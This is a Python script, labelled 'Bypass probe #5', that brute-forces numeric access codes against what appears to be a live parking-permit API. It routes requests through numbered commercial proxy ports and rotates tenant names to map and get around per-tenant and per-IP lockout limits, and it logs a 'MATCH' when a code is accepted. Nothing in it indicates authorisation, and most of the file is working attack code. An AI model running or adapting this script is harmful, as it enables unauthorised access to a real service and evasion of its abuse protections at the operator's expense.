#!/usr/bin/env python3
"""Bypass probe #5: tenant-rotation budget + per-IP counter scope.

Phase 1: 14 failed attempts, ONE port (8019), tenant "384 Transport",
         codes 9300-9313.
  - Expect ~10x 401 then "Policy is locked" (per-tenant 5-min budget,
    threshold ~10). Watch for "from this ip" (24h IP lock) anywhere.
  - If NO ip-lock message after 14 fails: the per-IP counter is NOT a
    simple global-per-IP one (earlier probes established ~10 fails -> 24h
    ban in single-tenant use), i.e. it is keyed per tenant too, or has a
    higher threshold.

Phase 2: same port 8019, THIRD tenant "231 Waypoint", codes 9400-9402.
  - 401 -> fresh tenant gets fresh budget on the same IP: tenant rotation
    resets BOTH tiers -> big throughput bypass.
  - "locked ... from this ip" -> IP tier is global; 8019 is spent.
"""
import time
from datetime import datetime

import requests

URL = "https://api.propertyboss.io/v1/permits/temporary"
GUEST_POLICY = "vrx2zeq3515h56pkzg02kjy9kc"
LOCATION = "k564q1ekn15p9dyg0a57xrm178"

BASE = {
    "location": LOCATION,
    "policy": GUEST_POLICY,
    "vehicle": "GAY876",
    "space": "GUEST/VISITOR",
    "duration": "PT24H",
    "notes": "BMW",
    "name": "Gay Park",
    "email": "iamgay@gmail.com",
    "tel": "9092849078",
}
PORT = 8019
PROXY = f"http://dc.oxylabs.io:{PORT}"


def ts():
    return datetime.now().strftime("%H:%M:%S")


def log(msg):
    print(f"[{ts()}] {msg}", flush=True)


def req(code, tenant):
    data = dict(BASE, tenant=tenant, token=code)
    started = time.monotonic()
    try:
        r = requests.post(URL, data=data, params=data, timeout=15,
                          proxies={"http": PROXY, "https": PROXY})
        ms = int((time.monotonic() - started) * 1000)
        body = (r.text or "")[:200]
        log(f"code={code} tenant={tenant!r} -> {r.status_code} ({ms}ms) "
            f"{body}")
        return r.status_code, body
    except requests.RequestException as exc:
        log(f"code={code} tenant={tenant!r} -> ERROR {exc}")
        return None, str(exc)


if __name__ == "__main__":
    log("=== probe5 phase 1: 384 Transport, 14 fails, port 8019 ===")
    for k in range(14):
        code = f"{9300 + k:04d}"
        status, body = req(code, "384 Transport")
        low = body.lower()
        if "from this ip" in low:
            log(f"-> IP lock (24h) on attempt #{k + 1}: IP counter is "
                "GLOBAL per IP (tenant rotation does not reset it).")
            break
        if "locked" in low:
            log(f"-> 384 policy lock on attempt #{k + 1} "
                f"(threshold check: expect ~10). No IP-lock message seen, "
                "so far the per-IP counter is NOT global.")
            break
        time.sleep(0.4)
    else:
        log("-> No lock after 14 attempts?! Unexpected.")

    log("=== probe5 phase 2: third tenant 231 Waypoint, same port 8019 ===")
    for k in range(3):
        code = f"{9400 + k:04d}"
        status, body = req(code, "231 Waypoint")
        low = body.lower()
        if "from this ip" in low:
            log("-> IP lock: IP counter is GLOBAL per IP; 8019 spent. "
                "Tenant rotation only resets the 5-min tier.")
            break
        if "locked" in low:
            log(f"-> 231 Waypoint locked on attempt #{k + 1}: odd, fresh "
                "tenant should have budget (key might be policy+tenant?)")
            break
        if status in (200, 201):
            log(f"-> MATCH on 231 Waypoint for {code}!")
            break
    else:
        log("-> 231 Waypoint got fresh budget on the same IP: tenant "
            "rotation resets BOTH lock tiers.")
    log("=== probe5 done ===")